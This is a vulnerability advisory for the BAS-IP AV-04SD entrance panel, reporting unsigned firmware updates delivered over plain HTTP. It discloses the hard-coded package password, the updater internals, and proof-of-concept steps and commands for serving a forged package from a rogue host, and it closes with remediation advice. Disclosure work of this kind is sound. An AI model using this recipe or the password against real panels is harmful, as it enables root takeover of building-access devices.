# BAS-IP AV-04SD — Firmware updates are never signature-checked: OTA metadata and image come over plain HTTP, the package is protected only by a hard-coded ZIP password and CRC-32

| Field | Value |
|---|---|
| CVE ID | Pending (reserved) |
| CWE | CWE-494 Download of Code Without Integrity or Authenticity Check (with CWE-347, CWE-798, CWE-319) |
| CVSS 3.1 | 7.1 `CVSS:3.1/AV:A/AC:H/PR:N/UI:R/S:U/C:H/I:H/A:H` |
| Affected firmware | av-04sd-3.14.2-2026-10-26.img (3.14.2, 2026-10-26) |
| SHA-256 | e5861be31524656b3a4c9183466fe9301b22a9624de9091fc08bf0c0fbc2cb09 |
| Vendor | BAS-IP (DNAKE intercom platform, Allwinner SoC, Android 4.4 userland) |
| Firmware ID | B16-24 |
| Report date | 2026-12-29 |

## CVE Submission Summary
The BAS-IP AV-04SD firmware update mechanism performs no cryptographic signature verification and retrieves OTA metadata and images over unauthenticated plain HTTP. A network-adjacent attacker who intercepts an update check can supply a forged package protected only by a hard-coded ZipCrypto password and CRC-32, which the unmodified vendor updater accepts; dynamic testing under full-system QEMU confirmed rogue-HTTP download and package acceptance.

- **Affected Product & Firmware:** BAS-IP AV-04SD entrance panel, firmware 3.14.2 (`av-04sd-3.14.2-2026-10-26.img`, SHA-256 `e5861be31524656b3a4c9183466fe9301b22a9624de9091fc08bf0c0fbc2cb09`).
- **Vulnerability Type & CWE:** CWE-494 Download of Code Without Integrity or Authenticity Check (with CWE-347, CWE-798, CWE-319); CVSS 3.1: 7.1 (`CVSS:3.1/AV:A/AC:H/PR:N/UI:R/S:U/C:H/I:H/A:H`).
- **Vulnerable Component / Function:** `/dnake/bin/bas_upd` OTA `check`/`update` logic (`0x88f0`, `0x89de-0x8ac2`, `0x94f4`), burn routine `0x7d0c`, and `desktop` web upload path invoking `update-nck`.
- **Attack Vector & Preconditions:** Adjacent network on-path position (ARP/DNS spoofing, rogue DHCP, or compromised gateway) intercepting an HTTP update check (user interaction required); forged ZIP uses hard-coded password `Sheej2hu`. An authenticated web user can alternatively upload a package via `update-nck`.
- **Confirmed Impact:** Unauthenticated acceptance and HTTP download of attacker-crafted firmware metadata and payload, leading to installation of attacker-controlled system software on `/dev/block/nande` and root-level control of the panel (with additional root script execution via `upgrade` daemon paths).

## Summary
The BAS-IP AV-04SD entrance panel installs firmware with the vendor updater `/dnake/bin/bas_upd`. An update
package is a ZIP whose members are "encrypted" with the traditional PKWARE cipher (ZipCrypto) using the fixed
password `Sheej2hu` compiled into the updater; nothing in the update chain verifies a digital signature. The
OTA metadata (`version.json`) and the package itself are fetched with `curl` from an `http://` URL, so an
on-path attacker on the panel's LAN (ARP/DNS spoofing, rogue DHCP, compromised gateway) who intercepts an
update check can serve a crafted package that the unmodified updater accepts (`check: 'version.json'` / `OK`).
Full-system QEMU testing with the unmodified vendor userland confirmed that a forged package served over plain HTTP is downloaded by the vendor `curl` and accepted by `bas_upd` (`check: 'version.json'` / `OK`).
Once the package is installed, the attacker's image is written raw to the NAND partition
`/dev/block/nande` and runs as the panel's system software after the reboot — full control of the device.

## Vulnerability Details

**Image format.** The `.img` file is one CramFS v2 file system (24,891,392 bytes) plus a 204-byte trailer
(magic `0x00010000`, size, `0x5B2E5F18`, string `dnake`, rest zeros). There is no container, signature or
public key anywhere in the image; the only integrity value is the CramFS superblock CRC-32 (`0xc4b950e7`).

**Updater configuration (`bin/bas_upd`, ARM EABI5, Bionic, stripped, sha256 `da26d5e1…`).** Its
`.init_array` initializer at `0x2820-0x2840` hands six constants to the updater object (`bl 0x5874`): the
default OTA URL (`0x2860`, `http://192.168.2.251/firmware/version.json`), the download command (`0x288c`,
`/dnake/bin/curl --connect-timeout 3`), the work directory (`0x28b0`, `/dnake/data`), the target partition
(`0x28bc`, `/dev/block/nande`), `/dnake` (`0x28d0`), and the ZIP password (`0x28d8`, `Sheej2hu`).
`readelf -d` lists only `liblog.so`, `libc.so`, `libm.so`, `libstdc++.so`, `libdl.so` — no crypto library —
and the binary contains no RSA/ECC/SHA-verify symbol or string; the only "crypto" is ZipCrypto inside the
statically linked minizip.

![image](image/1.png)

**What `check` does (`0x89de-0x8ac2`, loop inside function `0x88f0`).** For the package found in
`/dnake/data/update/` the updater selects a member by its `.img` literal test (`0x89de-0x8a1c`, literal
`0x2c390`), opens an archive member with the stored password (`bl 0x4b64` at `0x8a2e`), prints
`check: '<member>'` (`0x8b9c`), streams the member through minizip (`bl 0x4b7a`, CRC-32) and prints `OK`
(`0x8c00`); failures map to `bad archive` (-100), `param error` (-102), `crc error` (-105) or `arc error %i`.
The `.img` check is not a gate on the outer package filename, and `check` reads and CRC-checks only the
`version.json` member: a package whose image member has a flipped byte still passes (see
`## Emulation Verification`), while a wrong password or corrupted `version.json` causes exit code 1 without
printing an error string. Exit code 34 indicates a package version that is not newer than the installed
version (no check performed), and exit code 2 follows a completed `check` returning `OK`. A CRC-32 is
recomputable by anyone, so it is an integrity check against corruption, not an authenticity check.

![image](image/2.png)

**OTA transport and package format.** `/dnake/bin/version.json` of the shipped firmware points to
`http://cdn.bas-ip.com/firmware/ota/individual-panels/av-04sd/av-04sd-3.14.2-ota.img` (no TLS). That vendor
package is a ZIP with two ZipCrypto members, `version.json` and `av-04sd-3.14.2-2026-10-26.img`, and opens
with the password embedded in `bas_upd`; its image member is byte-identical to the audited firmware file.
An attacker reproduces this layout with arbitrary content (`poc/craft_ota.py`).

![image](image/3.png)

**From acceptance to flash.** The `upd-file` handler (`0x94f4`) prints the installed and the package version,
parses the package's `version.json` (`0x7248`: `version`, `device_name`, `device_type`, `device_model`, `date`,
`description`, `url_address` must exist), compares the versions (`0x7a6c`, by its observed behaviour) and then calls the burn routine
`0x7d0c` (`0x967a`). The burn routine stops the panel applications (`kill_app : %i`), opens the `.img` member
with the stored password (`unzOpenCurrentFilePassword error`, string `0x829c`) and streams it to the partition
configured at `0x28bc` (`burning...` `0x82c8`, `write: %zd/%zd` `0x82e8`, `unzReadCurrentFile error` `0x82f8`).
The web backend `desktop` drives the same binary for an uploaded file with the argument `update-nck`
(`0xcf0f0-0xcf12c`, `execl`-style call at `0xcf11c`, `r2 = 0xcf130 "update-nck"`), documented by the updater
itself (usage string at `0x9f78`) as "update from file without check file and reboot". The local `upgrade` daemon additionally flashes
bootloader/kernel partitions after a CRC-32 test only (`image crc32 error.`, `burnin_flash start...`) and runs
`sh /var/install.sh` from a ZIP (`burnin_zip`), which turns a forged package into arbitrary root script execution.

## Proof of Concept
Attacker steps (what `poc/craft_ota.py` builds): encrypt `version.json` (version `9.99.99`, model `av-04sd`) and
an arbitrary `av-04sd-9.99.99.img` with ZipCrypto password `Sheej2hu`, store both CRC-32 values in the ZIP
headers, and serve them over HTTP as `version.json` / `poc-ota.img` at the URL the panel is pointed to.

Lab reproduction (unmodified vendor userland in QEMU, see `## Emulation Verification`):
```sh
bash poc/emu/reproduce.sh        # unpack -> craft -> boot -> PoC steps, ~2 min, writes only <report_dir>/_work
# single steps: poc/unpack_cramfs.py, poc/emu/fetch_deps.sh, poc/craft_ota.py, poc/emu/build_guest.sh,
#               poc/emu/run_vm.py (VM + lab shell), poc/emu/lab.sh, poc/emu/guest_poc.sh (in-guest steps V A B P S D)
```
Observed in the guest (`cd /dnake/data && bas_upd update http://<rogue>/version.json`, rogue server on guest
loopback standing in for the intercepted `cdn.bas-ip.com`):
```
current ver 3.14.2 at 26.10.2026 model: AV-04SD - Panel
url: http://cdn.bas-ip.com/firmware/ota/individual-panels/av-04sd/av-04sd-3.14.2-ota.img
ver 9.99.99 at 29.12.2026 model: AV-04SD - Panel
url: http://127.0.0.1:8080/poc-ota.img
/dnake/bin/curl --connect-timeout 3 --output /dnake/data/update/poc-ota.img http://127.0.0.1:8080/poc-ota.img
check: 'version.json'
OK
```
The attacker package is downloaded over plain HTTP by the vendor `curl` and accepted; a package built with a
different password or with a corrupted `version.json` is refused (exit code 1, no message).

![image](image/5_emulation.png)

## Impact
An unauthenticated attacker on the panel's network path who intercepts one update check (manually started or
scheduled by the panel) substitutes the firmware image: persistent code execution with root privileges on the
intercom panel after reboot (calls, audio/video, settings and credentials stored on the panel, its network). Through the `upgrade`
daemon's `burnin_zip`/`burnin_flash` paths a package can also run arbitrary shell commands as root and replace
bootloader/kernel partitions. An authenticated web user gets the same result through the upload endpoint
(`update-nck`, no check at all). CVSS assumes an adjacent on-path attacker (AV:A/AC:H) and that an update check
must be triggered (UI:R).

## Suggested Remediation
1. Sign the update package (e.g. Ed25519/RSA-PSS over the image) with a vendor key and verify the signature in
   `bas_upd` against a public key stored outside the updatable partition before anything is written; drop the
   reliance on the `Sheej2hu` password and CRC-32.
2. Serve `version.json` and images over HTTPS with certificate validation (or pin the update server), and reject
   downgrades/unknown `device_model` values.
3. Remove the `update-nck` "without check" path from the web upload flow and require the signature check for every
   entry point (upload, OTA, MQTT, `upgrade` daemon).

## Emulation Verification
- **Setup: full-system QEMU.** `qemu-system-arm -M virt,highmem=off -cpu cortex-a15 -m 768M` with the Debian
  `vmlinuz-6.1.0-50-armmp` kernel; the firmware's `/dnake` partition is copied unmodified into the initramfs
  (`bas_upd` sha256 unchanged) and the vendor `/dnake/bin/init.rc` is run with Android `mksh`. The Android 4.4
  runtime (`/system/bin/linker`, Bionic libraries) comes from Google's API-19 emulator image. Command:
  `python3 -I poc/emu/run_vm.py --work _work --out _work/out` (full argv in `poc/emu/evidence/qemu-command.txt`),
  guest steps via the lab shell: `sh /tmp/guest_poc.sh V|A|B|P|S|D`.
- **Observed (2026-12-29 15:45-15:52 CST, transcripts in `poc/emu/evidence/`):** the vendor stack boots
  (`monitor`, `desktop`, `upgrade`, `dnake_nvs`; TCP 80/81/8554/9800 listening) and `desktop` serves the panel
  UI on :80 with `HTTP/1.1 200 OK`, body identical to the firmware's `http/index.html` (1551 bytes).
  * `bas_upd check`, genuine vendor package `av-04sd-3.14.2-ota.img`: `ver 3.14.2 … url: …`, exit 34, no check performed (package version equals the installed 3.14.2).
  * `bas_upd check`, attacker package `poc-ota.img` (declared 9.99.99): `check: 'version.json'` / `OK`, exit 2.
  * same package, one byte of the **image member** changed: still `check: 'version.json'` / `OK` (the payload is not read by `check`).
  * same package, one byte of the **version.json member** changed: exit 1, no output (CRC failure).
  * same package encrypted with another password: exit 1, no output.
  * attacker package named `poc-ota.bin`: still `OK` — the `.img` suffix is not enforced on the package name.
  * `bas_upd update http://127.0.0.1:8080/version.json` (test HTTP server on guest loopback representing the intercepted update host): rogue server log shows `GET /version.json` and `GET /poc-ota.img`, then `check: 'version.json'` / `OK`, exit 2.

![image](image/4_emulation.png)

| Static finding | Dynamic result |
|---|---|
| No signature verification, no crypto library in `bas_upd` | Confirmed: forged package accepted with `OK` |
| `Sheej2hu` is the package password | Confirmed: genuine vendor package opens with it; other password → exit 1 |
| OTA metadata and image over plain HTTP via `/dnake/bin/curl` | Confirmed: both fetched from the test HTTP server |
| Package CRC-32 is the only integrity check | `check` reads and CRC-checks only `version.json`; image member is not read at check time |
| `.img` package file naming convention | `.img` suffix is not enforced on the package filename: `poc-ota.bin` passes `check` |

## References
- Firmware URL: https://cdn.bas-ip.com/firmware/manual/individual-panels/av-04sd/av-04sd-3.14.2-2026-10-26.img
- OTA package (referenced by the firmware's `version.json`): http://cdn.bas-ip.com/firmware/ota/individual-panels/av-04sd/av-04sd-3.14.2-ota.img
- Firmware ID: B16-24 — files: `README.md`, `meta.json`, `image/1-3.png` (static), `image/4_emulation.png`,
  `image/5_emulation.png`, `poc/` (unpacker, package crafter, disassembler, QEMU environment), `poc/emu/evidence/`,
  `emulation_evidence/` (additional boot record).
